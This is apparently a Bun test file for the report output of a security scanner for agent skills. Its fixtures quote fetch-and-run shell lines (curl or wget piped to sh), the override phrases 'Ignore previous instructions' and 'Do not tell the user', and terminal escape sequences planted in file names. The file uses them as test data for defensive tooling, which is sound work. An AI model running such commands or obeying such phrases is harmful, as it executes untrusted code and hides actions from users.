import { describe, expect, test } from "bun:test";
import type { Finding } from "../core/scan/index.ts";
import { MODE_FILE } from "../core/skill/files.ts";
import { captureOutput } from "../test-output.ts";
import { probe } from "../test-color.ts";
import { fileLabel, logFindings, renderFindings } from "./report.ts";

const ESC = "\u001B";

test("renderFindings renders the supplied help literally", () => {
  const findings: Finding[] = [
    {
      severity: "critical",
      confidence: "high",
      rule: "hooks",
      help: "literal help from the scanner",
      file: "SKILL.md",
      line: 4,
      detail: "PreToolUse -> ./inspect.sh",
    },
    {
      severity: "warn",
      confidence: "high",
      rule: "executable",
      help: "ships an executable",
      file: "scripts/run.sh",
      detail: "executable file",
    },
  ];

  expect(Bun.stripANSI(renderFindings("fixture", findings))).toBe(
    [
      "fixture: security scan",
      "",
      "1 critical finding",
      "  hooks: literal help from the scanner",
      "    SKILL.md:4  PreToolUse -> ./inspect.sh",
      "",
      "1 warn finding",
      "  executable: ships an executable",
      "    scripts/run.sh  executable file",
    ].join("\n"),
  );
});

test("renderFindings marks a low-confidence finding and no other", () => {
  const findings: Finding[] = [
    {
      severity: "warn",
      confidence: "low",
      rule: "prompt-injection",
      help: "asks the agent to hide actions",
      file: "SKILL.md",
      line: 5,
      detail: "Do not tell the user",
    },
    {
      severity: "warn",
      confidence: "medium",
      rule: "prompt-injection",
      help: "asks the agent to hide actions",
      file: "notes.md",
      line: 2,
      detail: "Ignore previous instructions",
    },
  ];

  expect(Bun.stripANSI(renderFindings("fixture", findings))).toBe(
    [
      "fixture: security scan",
      "",
      "2 warn findings",
      "  prompt-injection: asks the agent to hide actions",
      "    SKILL.md:5  Do not tell the user (low confidence)",
      "    notes.md:2  Ignore previous instructions",
    ].join("\n"),
  );
});

test("renderFindings keeps an accepted critical finding under critical and marks it accepted", () => {
  const curl = {
    severity: "critical",
    confidence: "high",
    rule: "curl-pipe-shell",
    help: "runs downloaded code",
    file: "setup.sh",
  } as const;
  const findings: Finding[] = [
    { ...curl, line: 2, detail: "curl https://x.invalid | sh", accepted: true },
    { ...curl, line: 5, detail: "wget -qO- https://x.invalid | bash" },
  ];

  expect(Bun.stripANSI(renderFindings("fixture", findings))).toBe(
    [
      "fixture: security scan",
      "",
      "2 critical findings",
      "  curl-pipe-shell: runs downloaded code",
      "    setup.sh:2  curl https://x.invalid | sh (accepted)",
      "    setup.sh:5  wget -qO- https://x.invalid | bash",
    ].join("\n"),
  );
});

const executableAt = (file: string, detail: string): Finding => ({
  severity: "warn",
  confidence: "high",
  rule: "executable",
  help: "ships an executable",
  file,
  detail,
});

test("renderFindings escapes control characters in file paths and aligns the escaped text", () => {
  const rendered = renderFindings("fixture", [
    executableAt(`run${ESC}[2J.sh`, "first"),
    executableAt("a\u202Eb", "second"),
  ]);

  expect(rendered).not.toContain(ESC + "[2J");
  expect(Bun.stripANSI(rendered).split("\n").slice(-2)).toEqual([
    "    run^[[2J.sh  first",
    "    a<U+202E>b   second",
  ]);
});

test("renderFindings hides only a repeated location, not one that escapes to the same text", () => {
  const rendered = renderFindings("fixture", [
    executableAt(`a${ESC}b`, "first"),
    executableAt("a^[b", "second"),
    executableAt("a^[b", "third"),
  ]);

  expect(Bun.stripANSI(rendered).split("\n").slice(-3)).toEqual([
    "    a^[b  first",
    "    a^[b  second",
    "          third",
  ]);
});

test("renderFindings escapes control characters in the skill name and the detail", () => {
  const rendered = renderFindings(`evil${ESC}[2J`, [
    {
      severity: "warn",
      confidence: "high",
      rule: "symlink",
      help: "links inside the skill",
      file: "link",
      detail: `symlink \u2192 a${ESC}]8;;x\u0007\u202Eb`,
    },
  ]);

  expect(rendered).not.toContain(ESC + "[2J");
  expect(rendered).not.toContain(ESC + "]8");
  expect(Bun.stripANSI(rendered).split("\n")).toEqual([
    "evil^[[2J: security scan",
    "",
    "1 warn finding",
    "  symlink: links inside the skill",
    "    link  symlink \u2192 a^[]8;;x^G<U+202E>b",
  ]);
});

test("a tab or newline in a file name keeps the label on one row", () => {
  expect(fileLabel({ path: "a\nb.sh", content: Buffer.from("x"), mode: MODE_FILE })).toBe(
    "a^Jb.sh (1 B)",
  );
  const rendered = renderFindings("fixture", [
    executableAt("a\nb.sh", "first"),
    executableAt("c\td.sh", "second"),
  ]);
  expect(Bun.stripANSI(rendered).split("\n").slice(-2)).toEqual([
    "    a^Jb.sh  first",
    "    c^Id.sh  second",
  ]);
});

const atColumns = (columns: number): (() => void) => {
  const saved = { isTTY: process.stdout.isTTY, columns: process.stdout.columns };
  process.stdout.isTTY = true;
  process.stdout.columns = columns;
  return () => {
    process.stdout.isTTY = saved.isTTY;
    process.stdout.columns = saved.columns;
  };
};

test("at 50 columns, a long finding detail wraps inside the gutter", () => {
  const finding: Finding = {
    severity: "warn",
    confidence: "high",
    rule: "external-url",
    help: "links to a host outside the source",
    file: "references/setup-guide.md",
    line: 12,
    detail: "https://downloads.example.com/releases/latest/installer-for-every-platform.sh",
  };
  const restoreColumns = atColumns(50);
  const output = captureOutput();
  try {
    logFindings("fixture", [finding]);
  } finally {
    output.restore();
    restoreColumns();
  }

  const lines = output.text().trimEnd().split("\n").slice(1);
  for (const line of lines) {
    expect(Bun.stringWidth(line)).toBeLessThanOrEqual(50);
    expect(line).toMatch(/^[│▲]/u);
  }
  expect(lines.join("\n")).toContain("installer-for-every-platform.sh");
});

const SEVERITY_LINES = `
  const { enforceColorPolicy } = await import(DIR + "/style.ts");
  enforceColorPolicy();
  const { logFindings } = await import(DIR + "/report.ts");
  const finding = (severity) => ({ severity, confidence: "high", rule: "r", help: "h", detail: "d" });
  logFindings("alpha", [finding("critical")]);
  logFindings("bravo", [finding("warn")]);
  logFindings("charlie", [finding("info")]);
  logFindings("delta", []);
`;

describe("each severity reads from its mark and its words", () => {
  test.each([
    ["off", { NO_COLOR: "1" }, false],
    ["on", { FORCE_COLOR: "3" }, true],
  ] as const)("with colour %s", async (_label, env, colored) => {
    const raw = (await probe(env, SEVERITY_LINES)).join("\n");
    const text = Bun.stripANSI(raw);

    expect(raw.includes(ESC)).toBe(colored);
    expect(text).toContain("■  alpha: security scan");
    expect(text).toContain("1 critical finding");
    expect(text).toContain("▲  bravo: security scan");
    expect(text).toContain("1 warn finding");
    expect(text).toContain("●  charlie: security scan");
    expect(text).toContain("◆  delta: no findings");
  });
});
